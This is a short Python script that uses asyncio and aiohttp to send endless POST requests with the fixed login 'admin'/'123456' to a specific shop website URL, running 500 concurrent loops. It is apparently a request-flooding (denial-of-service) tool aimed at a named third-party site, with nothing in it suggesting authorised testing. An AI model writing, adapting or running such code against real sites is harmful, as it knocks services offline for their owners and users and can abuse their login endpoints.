import asyncio
import aiohttp

URL = "https://shopmanhcuong.com/pro/37885"
POST_DATA = {"username": "admin", "password": "123456"}
CONCURRENT = 500

async def send_post(session):
    while True:
        try:
            async with session.post(URL, data=POST_DATA) as resp:
                print("POST:", resp.status)
        except Exception as e:
            print("Fail:", e)

async def main():
    async with aiohttp.ClientSession() as session:
        tasks = [send_post(session) for _ in range(CONCURRENT)]
        await asyncio.gather(*tasks)

asyncio.run(main())
